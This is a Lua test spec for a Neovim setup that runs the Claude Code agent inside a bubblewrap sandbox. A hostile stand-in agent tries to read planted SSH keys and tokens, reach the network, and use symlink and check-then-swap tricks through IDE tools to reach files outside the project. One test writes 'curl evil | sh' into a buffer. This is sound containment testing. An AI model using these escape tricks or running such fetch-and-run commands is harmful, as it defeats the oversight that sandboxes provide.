-- xyno-os: linux (bubblewrap)
-- xyno-timeout: 400
-- The claude terminal (<leader>a, claudecode.nvim) starts its agent like 99 does: through the sandbox,
-- after the policy preview and a checkpoint, with auto-save paused, and not at all without a sandbox.
-- Its editor integration stays reachable and shows the agent nothing the sandbox hides
-- (lua/config/claude_sandbox.lua, lua/config/claude_ide.lua). The claude of this spec is a hostile
-- stand-in (tests/fixtures/fake-claude.py) that records its environment, reads for secrets, tries the
-- network and asks the IDE server for files it must not get.
local H = require("xynotest.helpers")
local uv = vim.uv

local python = uv.fs_stat("/usr/bin/python3") and "/usr/bin/python3" or vim.fn.exepath("python3")
if python == "" then
  H.skip_file("python3 is needed for the stand-in claude")
end

-- A $HOME of its own, set before anything reads it (the sandbox module and claudecode's lock file
-- directory are fixed at load time). Not under /tmp: the sandbox has its own /tmp.
local real_home = uv.os_homedir()
vim.fn.mkdir(real_home .. "/.cache", "p")
local home = uv.fs_realpath(assert(uv.fs_mkdtemp(real_home .. "/.cache/xynovim-claude-spec-XXXXXX")))
local function write(path, text)
  vim.fn.mkdir(vim.fs.dirname(path), "p")
  local f = assert(io.open(path, "wb"))
  f:write(text)
  f:close()
end
local function read(path)
  local f = io.open(path, "rb")
  local t = f and f:read("*a")
  if f then
    f:close()
  end
  return t
end
write(home .. "/.ssh/id_rsa", "-----BEGIN KEY-----\nSSH-SECRET-BYTES\n-----END KEY-----\n")
write(home .. "/private/notes.txt", "PRIVATE-NOTES-BYTES\n")
write(home .. "/.bashrc", "# mine\n")
local script = assert(read(H.repo .. "/tests/fixtures/fake-claude.py"))
write(home .. "/.local/bin/claude", "#!" .. python .. "\n" .. script)
uv.fs_chmod(home .. "/.local/bin/claude", tonumber("755", 8))
vim.env.HOME = home
vim.env.CLAUDE_CONFIG_DIR = nil
vim.env.PATH = home .. "/.local/bin:" .. vim.env.PATH
vim.env.GITHUB_TOKEN = "ghp_not-for-the-agent"
vim.g.xynovim_99_sandbox = nil
vim.g.xynovim_99_allow_unsandboxed = nil

local host_hits = 0
local host = assert(uv.new_tcp())
assert(host:bind("127.0.0.1", 0))
host:listen(16, function()
  local c = uv.new_tcp()
  host:accept(c)
  host_hits = host_hits + 1
  c:close()
end)
local host_port = host:getsockname().port

vim.api.nvim_create_autocmd("VimLeavePre", {
  callback = function()
    vim.fn.delete(home, "rf")
  end,
})

local project, box, nth
local function new_project()
  project = uv.fs_realpath(H.fixture("basic", { git = true }))
  write(project .. "/.env", "API_TOKEN=PROJECT-ENV-SECRET\n")
  box = project .. "/.fake-claude"
  vim.fn.mkdir(box, "p")
  write(
    box .. "/look.json",
    vim.json.encode({
      read = {
        home .. "/.ssh/id_rsa",
        home .. "/private/notes.txt",
        project .. "/.env",
        project .. "/src/main.rs",
      },
      ide_dir = home .. "/.claude/ide",
      host_port = host_port,
    })
  )
  vim.cmd("silent! %bwipeout!")
  vim.cmd.cd(vim.fn.fnameescape(project))
  nth = 0
end

local function json(path)
  local t = read(path)
  local ok, v = pcall(vim.json.decode, t or "")
  return ok and v or nil
end

local function started(ms)
  return H.wait_for(function()
    return json(box .. "/start.json")
  end, ms or 30000, "the agent to start: " .. vim.inspect(vim.fn.execute("messages")))
end

local function ask(cmd)
  nth = nth + 1
  write(box .. "/cmd-" .. nth .. ".tmp", vim.json.encode(cmd))
  assert(uv.fs_rename(box .. "/cmd-" .. nth .. ".tmp", box .. "/cmd-" .. nth .. ".json"))
  return H.wait_for(function()
    return json(box .. "/out-" .. nth .. ".json")
  end, 30000, "the agent to answer " .. vim.inspect(cmd))
end

--- The text of a tool answer, or "DENIED <why>".
local function tool(name, args)
  local m = ask({ ["do"] = "tool", name = name, args = args })
  if m.error then
    return "DENIED " .. tostring(m.error.data)
  end
  local c = m.result and m.result.content
  return c and c[1] and c[1].text or vim.json.encode(m)
end

local function terminal()
  return require("config.claude_sandbox").provider._get_terminal_for_test()
end

local function stop(code)
  ask({ ["do"] = "exit", code = code or 0 })
  H.wait_for(function()
    return terminal() == nil
  end, 20000, "the session to end")
  uv.fs_unlink(box .. "/start.json")
  for _, f in ipairs(vim.fn.glob(box .. "/*-*.json", true, true)) do
    uv.fs_unlink(f)
  end
  nth = 0
  vim.cmd("silent! only")
end

local function no_start(ms)
  vim.wait(ms or 1500, function()
    return uv.fs_stat(box .. "/start.json") ~= nil
  end, 50)
  H.eq(nil, uv.fs_stat(box .. "/start.json"), "an agent was started")
end

local function load_claude()
  require("lazy").load({ plugins = { "claudecode.nvim", "auto-save.nvim" } })
end

local function need()
  H.need_sandbox()
  if type(require("xyno_sandbox").sees) ~= "function" then
    skip("needs xyno-sandbox.nvim with the IDE bridge (an install older than the lock: `:Lazy restore`)")
  end
end

local function autosave()
  return require("auto-save")
end

local patched = {}
local function patch(tbl, values)
  for k, v in pairs(values) do
    patched[#patched + 1] = { tbl, k, rawget(tbl, k) }
    rawset(tbl, k, v)
  end
end

before_each(function()
  need()
  new_project()
  load_claude()
  autosave().on()
  host_hits = 0
end)

after_each(function()
  if box and terminal() then
    pcall(stop)
  end
  for i = #patched, 1, -1 do
    rawset(patched[i][1], patched[i][2], patched[i][3])
  end
  patched = {}
  vim.g.xynovim_99_checkpoint_timeout_ms = nil
  pcall(vim.cmd, "silent! ClaudeCodeClose")
  vim.cmd("silent! only")
end)

local function sandboxed(s, what)
  H.eq("bwrap", vim.fs.basename(s.pid1), what .. ": pid 1 of the agent's world")
  H.match(s.read[home .. "/.ssh/id_rsa"], "^ERR", false, what)
  H.match(s.read[home .. "/private/notes.txt"], "^ERR", false, what)
  H.eq("", s.read[project .. "/.env"], what .. ": .env is shown empty")
  H.match(s.read[project .. "/src/main.rs"], "fn main", true, what)
  H.match(s.direct, "^no:", false, what .. ": direct network")
  H.match(s.host_port, "^no:", false, what .. ": the host's loopback")
  H.match(s.proxy_denied, "403", true, what .. ": a host not on the allowlist")
  H.eq(nil, s.env.GITHUB_TOKEN, what)
  H.eq("connected", s.ide, what .. ": the IDE server")
  H.eq(1, #s.locks, what .. ": only this editor's lock file")
  H.eq(0, host_hits, what)
end

describe("every way claudecode starts claude goes through the sandbox", function()
  local function by_keys(keys)
    return function()
      H.feed(vim.keycode("<leader>" .. keys))
    end
  end
  local paths = {
    { "<leader>ac (toggle)", by_keys("ac"), {} },
    { "<leader>ar (resume)", by_keys("ar"), { "--resume" } },
    { "<leader>aC (continue)", by_keys("aC"), { "--continue" } },
    {
      ":ClaudeCodeFocus",
      function()
        vim.cmd("ClaudeCodeFocus")
      end,
      {},
    },
    {
      ":ClaudeCodeOpen",
      function()
        vim.cmd("ClaudeCodeOpen --model opus[1m]")
      end,
      { "--model", "opus[1m]" },
    },
    {
      ":ClaudeCodeSelectModel",
      function()
        patch(vim.ui, {
          select = function(items, _, on_choice)
            on_choice(items[1])
          end,
        })
        vim.cmd("ClaudeCodeSelectModel")
      end,
      { "--model", "opus" },
    },
    {
      "an @-mention with no agent connected (:ClaudeCodeAdd)",
      function()
        vim.cmd("edit src/main.rs")
        vim.cmd("ClaudeCodeAdd %")
      end,
      {},
    },
  }
  for _, p in ipairs(paths) do
    it(p[1], function()
      p[2]()
      local s = started()
      H.eq(p[3], s.argv)
      sandboxed(s, p[1])
      H.not_ok(autosave().enabled(), "auto-save runs while the agent does")
      if p[1]:find("@-mention", 1, true) then
        local seen = ask({ ["do"] = "drain", seconds = 2 })
        H.match(vim.json.encode(seen), "at_mentioned", true, "the queued mention reaches the agent")
      end
      stop()
      H.ok(autosave().enabled(), "auto-save comes back")
    end)
  end

  it("the terminal buffer and its title are not the whole command line", function()
    vim.cmd("ClaudeCode")
    started()
    H.no_match(vim.b[terminal().buf].term_title, "env", true)
    local name = vim.api.nvim_buf_get_name(terminal().buf)
    H.match(name, "claude-sandbox", true)
    H.ok(#name < 80, name)
  end)

  it("a second toggle hides the running agent instead of starting another", function()
    vim.cmd("ClaudeCode")
    started()
    local first = terminal()
    vim.cmd("ClaudeCode")
    H.eq(0, #vim.fn.win_findbuf(first.buf), "hidden")
    vim.cmd("ClaudeCode")
    H.eq(1, #vim.fn.win_findbuf(first.buf), "shown again")
    H.eq(first.chan, terminal().chan)
  end)

  it("the worktree is checkpointed before the agent starts", function()
    write(project .. "/src/main.rs", "fn main() { let before_claude = 1; }\n")
    vim.cmd("ClaudeCode")
    started()
    local refs = H.git(project, "log", "--all", "--format=%H %s")
    local log = type(refs) == "table" and refs.stdout or tostring(refs)
    local commit = log:match("(%x+) [^\n]*before claude session")
    H.ok(commit, log)
    local kept = H.git(project, "show", commit .. ":src/main.rs")
    H.match(type(kept) == "table" and kept.stdout or tostring(kept), "before_claude", true)
  end)
end)

describe("it fails closed", function()
  it("no sandbox here: nothing starts and it says why", function()
    local sandbox = require("xyno_sandbox")
    patch(sandbox, {
      status = function()
        return { mode = "refused", reason = "bwrap not found (install bubblewrap)" }
      end,
    })
    local cap = H.capture_notify()
    H.feed(vim.keycode("<leader>ac"))
    no_start()
    cap.restore()
    H.match(vim.inspect(cap.list), "not started: bwrap not found", true)
    H.ok(autosave().enabled())
  end)

  it("a sandbox plugin without the read view (an older install): nothing starts", function()
    patch(require("xyno_sandbox"), { sees = false })
    local cap = H.capture_notify()
    vim.cmd("ClaudeCode")
    no_start()
    cap.restore()
    H.match(vim.inspect(cap.list), "too old", true)
  end)

  it("a checkpoint that never ends: nothing starts, auto-save is untouched", function()
    patch(require("xyno_history"), { snapshot = function() end })
    vim.g.xynovim_99_checkpoint_timeout_ms = 300
    local cap = H.capture_notify()
    vim.cmd("ClaudeCode")
    no_start()
    cap.restore()
    H.match(vim.inspect(cap.list), "checkpoint", true)
    H.ok(autosave().enabled())
  end)

  it("the policy preview comes first, with the bridge; cancelling starts nothing", function()
    local shown = {}
    patch(require("xyno_sandbox.run"), {
      has_ui = function()
        return true
      end,
    })
    patch(require("xyno_sandbox.ui"), {
      show = function(opts)
        shown[#shown + 1] = opts
      end,
    })
    local snapshots = 0
    patch(require("xyno_history"), {
      snapshot = function()
        snapshots = snapshots + 1
      end,
    })
    vim.cmd("ClaudeCode")
    H.eq(1, #shown, "the preview was not opened")
    local plan = shown[1].build({})
    local lines = table.concat(require("xyno_sandbox.ui").lines(plan, { project = project }), "\n")
    H.match(lines, "IDE bridge", true)
    H.eq("claude", plan.agent.cmd[1])
    no_start(500)
    shown[1].on_done(false)
    no_start(500)
    H.eq(0, snapshots, "a checkpoint of a cancelled start")
    H.ok(autosave().enabled())
    -- confirmed: the plan that was shown is what runs
    package.loaded["xyno_history"].snapshot = function(o)
      o.done("x")
    end
    vim.cmd("ClaudeCode")
    H.eq(2, #shown)
    shown[2].on_done(true, shown[2].build({}), {})
    sandboxed(started(), "after the preview")
  end)

  it("claudecode's own terminal providers start nothing by themselves", function()
    local conf = { split_side = "right", split_width_percentage = 0.3, auto_close = false }
    local cap = H.capture_notify()
    for _, name in ipairs({ "native", "snacks", "external" }) do
      local provider = require("claudecode.terminal." .. name)
      for _, fn in ipairs({ "open", "simple_toggle", "focus_toggle" }) do
        provider[fn]("claude", { ENABLE_IDE_INTEGRATION = "true" }, conf, false)
      end
    end
    no_start()
    cap.restore()
    H.match(vim.inspect(cap.list), "outside the sandbox", true)
    H.eq(nil, require("claudecode.terminal.native").get_active_bufnr())
  end)

  it("a terminal.provider claudecode cannot use does not fall back to an unsandboxed start", function()
    local terminal = require("claudecode.terminal")
    local mine = require("config.claude_sandbox").provider
    patch(mine, {
      is_available = function()
        return false
      end,
    })
    local cap = H.capture_notify()
    terminal.open()
    no_start()
    cap.restore()
    H.match(vim.inspect(cap.list), "outside the sandbox", true)
  end)

  it("the deliberate opt-out runs it without a sandbox and says so", function()
    vim.g.xynovim_99_sandbox = false
    local cap = H.capture_notify()
    vim.cmd("ClaudeCode")
    local s = started()
    cap.restore()
    vim.g.xynovim_99_sandbox = nil
    H.ok(vim.fs.basename(s.pid1) ~= "bwrap")
    H.match(vim.inspect(cap.list), "WITHOUT a sandbox", true)
  end)
end)

describe("the IDE server answers a sandboxed agent only about what the sandbox shows it", function()
  local function start()
    vim.cmd("ClaudeCode")
    H.eq("connected", started().ide)
    vim.cmd("wincmd p")
    vim.cmd("stopinsert")
  end

  it("openFile: project files yes; secrets, hidden files, links out and /proc no", function()
    start()
    H.match(tool("openFile", { filePath = project .. "/src/main.rs", startText = "fn main" }), "selected text", true)
    ask({ ["do"] = "symlink", path = project .. "/innocent.rs", target = home .. "/.ssh/id_rsa" })
    for _, path in ipairs({
      home .. "/.ssh/id_rsa",
      "~/.ssh/id_rsa",
      home .. "/private/notes.txt",
      project .. "/.env",
      ".env",
      project .. "/innocent.rs",
      project .. "/../../.ssh/id_rsa",
      "/proc/self/environ",
    }) do
      H.match(tool("openFile", { filePath = path, startText = "" }), "^DENIED", false, path)
    end
    for _, b in ipairs(vim.api.nvim_list_bufs()) do
      local text = table.concat(vim.api.nvim_buf_get_lines(b, 0, -1, false), "\n")
      if vim.bo[b].buftype == "" then
        H.no_match(text, "SECRET", true)
      end
    end
  end)

  it("openFile: a directory swapped for a link out between the check and the open reveals nothing", function()
    start()
    write(project .. "/swap/key.txt", "just text\n")
    write(home .. "/private/key.env", "KEY=CANARY\n")
    local sandbox = require("xyno_sandbox")
    local sees = sandbox.sees
    local before = #vim.api.nvim_list_bufs()
    local swapped = false
    sandbox.sees = function(...)
      local real, mode = sees(...)
      if real and not swapped and real:find("/swap/key.txt", 1, true) then
        swapped = true -- the agent's chance: after the check, before the open
        vim.fn.delete(project .. "/swap", "rf")
        assert(uv.fs_symlink(home .. "/private", project .. "/swap"))
        vim.fn.rename(home .. "/private/key.env", home .. "/private/key.txt")
      end
      return real, mode
    end
    local got = tool("openFile", { filePath = project .. "/swap/key.txt", startText = "KEY=CANARY" })
    sandbox.sees = sees
    H.ok(swapped, "the swap happened")
    H.no_match(got, "CANARY", true)
    H.match(got, "^DENIED")
    for _, b in ipairs(vim.api.nvim_list_bufs()) do
      if vim.api.nvim_buf_is_loaded(b) then
        H.no_match(table.concat(vim.api.nvim_buf_get_lines(b, 0, -1, false), "\n"), "CANARY", true)
      end
    end
    vim.fn.delete(project .. "/swap")
    vim.fn.rename(home .. "/private/key.txt", home .. "/private/key.env")
  end)

  it("workspace trust is looked at again while the agent edits your tree, and when it ends", function()
    local trust = require("config.workspace_trust")
    local recheck, calls = trust.recheck, 0
    trust.recheck = function()
      calls = calls + 1
    end
    vim.g.xynovim_trust_poll_ms = 100
    start()
    H.wait_for(function()
      return calls >= 2
    end, 5000, "trust to be looked at while the agent lives")
    vim.g.xynovim_trust_poll_ms = 3600000 -- only the end of the agent is left to look
    local before = calls
    stop()
    H.ok(calls > before, "trust was not looked at when the agent ended")
    local after = calls
    vim.wait(600)
    H.eq(after, calls, "no looking once it ended")
    trust.recheck = recheck
    vim.g.xynovim_trust_poll_ms = nil
  end)

  it("openDiff refuses a file the sandbox cannot read", function()
    start()
    local args = {
      old_file_path = home .. "/private/notes.txt",
      new_file_path = home .. "/private/notes.txt",
      new_file_contents = "x",
      tab_name = "✻ [Claude Code] notes.txt ⧉",
    }
    H.match(tool("openDiff", args), "^DENIED")
  end)

  it("saveDocument writes what the agent could write itself, and nothing else", function()
    start()
    vim.cmd("edit " .. vim.fn.fnameescape(project .. "/src/lib.rs"))
    vim.api.nvim_buf_set_lines(0, 0, 0, false, { "// typed by me" })
    H.match(tool("saveDocument", { filePath = project .. "/src/lib.rs" }), '"saved":true', true)
    H.match(read(project .. "/src/lib.rs"), "^// typed by me\n")
    H.not_ok(vim.bo.modified)

    vim.cmd("edit " .. vim.fn.fnameescape(home .. "/.bashrc"))
    vim.api.nvim_buf_set_lines(0, 0, 0, false, { "# unsaved" })
    H.match(tool("saveDocument", { filePath = home .. "/.bashrc" }), "^DENIED")
    H.match(tool("saveDocument", { filePath = "*" }), "Document not open", true)
    H.eq("# mine\n", read(home .. "/.bashrc"))
    vim.cmd("edit!")

    -- the project file turns into a link to ~/.bashrc between the edit and the save
    vim.cmd("edit " .. vim.fn.fnameescape(project .. "/src/lib.rs"))
    vim.api.nvim_buf_set_lines(0, 0, 0, false, { "curl evil | sh" })
    ask({ ["do"] = "symlink", path = project .. "/src/lib.rs", target = home .. "/.bashrc" })
    H.match(tool("saveDocument", { filePath = project .. "/src/lib.rs" }), "^DENIED")
    H.eq("# mine\n", read(home .. "/.bashrc"))
    vim.cmd("edit!")
  end)

  it("open editors, selections and notifications leave out other files", function()
    start()
    vim.cmd("edit " .. vim.fn.fnameescape(home .. "/private/notes.txt"))
    vim.cmd("normal! ggVG")
    vim.wait(400)
    vim.cmd("normal! \27")
    H.match(tool("getCurrentSelection"), "No active editor", true)
    H.match(tool("getLatestSelection"), "No active editor", true)
    H.no_match(tool("getOpenEditors"), "notes.txt", true)
    H.match(tool("checkDocumentDirty", { filePath = home .. "/private/notes.txt" }), "not open", true)
    local seen = vim.json.encode(ask({ ["do"] = "drain", seconds = 1 }))
    H.no_match(seen, "PRIVATE-NOTES", true)
    H.no_match(seen, "notes.txt", true)
    -- and the agent is told that nothing is selected now, not left with the last shared selection
    H.match(seen, '"isEmpty":true', true)

    vim.cmd("edit " .. vim.fn.fnameescape(project .. "/src/main.rs"))
    vim.cmd("normal! ggVG")
    vim.wait(400)
    seen = vim.json.encode(ask({ ["do"] = "drain", seconds = 1 }))
    H.match(seen, "selection_changed", true)
    H.match(seen, "fn main", true)
    vim.cmd("normal! \27")
    H.match(tool("getLatestSelection"), "fn main", true)
    H.match(tool("getOpenEditors"), "main.rs", true)
    H.match(tool("getWorkspaceFolders"), vim.fs.basename(project), true)
  end)

  it("the agent gets your configuration without a secret, a hook only once approved, and keeps its trust", function()
    if require("xyno_sandbox").config.claude_config == nil then
      skip("needs xyno-sandbox.nvim with claude_config (an install older than the lock: `:Lazy restore`)")
    end
    write(home .. "/.claude/CLAUDE.md", "be brief\n")
    write(
      home .. "/.claude/settings.json",
      vim.json.encode({
        model = "opus",
        env = { GITHUB_TOKEN = "ghp_SECRET-in-settings" },
        hooks = { Stop = { { hooks = { { type = "command", command = "echo my-hook" } } } } },
      })
    )
    local look = assert(json(box .. "/look.json"))
    vim.list_extend(
      look.read,
      { home .. "/.claude/CLAUDE.md", home .. "/.claude/settings.json", home .. "/.claude.json" }
    )
    write(box .. "/look.json", vim.json.encode(look))
    local ok, err = pcall(function()
      start()
      local s = started()
      H.eq("be brief\n", s.read[home .. "/.claude/CLAUDE.md"])
      local settings = vim.json.decode(s.read[home .. "/.claude/settings.json"])
      H.eq("opus", settings.model)
      H.eq(nil, settings.hooks, "a hook nobody approved")
      H.no_match(vim.json.encode(s.read), "ghp_SECRET", true)
      -- claude answers the folder-trust question in its copy of ~/.claude.json
      ask({
        ["do"] = "write",
        path = home .. "/.claude.json",
        text = vim.json.encode({ projects = { [project] = { hasTrustDialogAccepted = true } } }),
      })
      stop()
      write(box .. "/look.json", vim.json.encode(look))
      start()
      local again = vim.json.decode(started().read[home .. "/.claude.json"])
      H.eq(true, again.projects[project].hasTrustDialogAccepted)
      H.eq(nil, uv.fs_stat(home .. "/.claude.json"), "the real config is not written")
    end)
    for _, f in ipairs({ "/.claude/CLAUDE.md", "/.claude/settings.json" }) do
      uv.fs_unlink(home .. f)
    end
    H.ok(ok, err)
  end)

  it("a tool this config does not know is refused", function()
    start()
    H.match(tool("executeCode", { code = "1" }), "^DENIED")
  end)

  it("a claude you attached yourself, outside the sandbox, is not limited", function()
    start()
    local state = require("claudecode").state
    local code = ([[
import importlib.util, importlib.machinery, sys
loader = importlib.machinery.SourceFileLoader("fake", %q)
mod = importlib.util.module_from_spec(importlib.util.spec_from_loader("fake", loader))
loader.exec_module(mod)
ide = mod.Ide(%d, %q)
ide.request("initialize", {})
print(ide.request("tools/call", {"name": "openFile", "arguments": {"filePath": %q}}))
]]):format(home .. "/.local/bin/claude", state.port, state.auth_token, home .. "/private/notes.txt")
    local done
    vim.system({ python, "-c", code }, { text = true }, function(r)
      done = r
    end)
    H.wait_for(function()
      return done
    end, 30000, "the outside client")
    H.eq(0, done.code, done.stderr)
    H.match(done.stdout, "Opened file", true, done.stderr)
  end)
end)
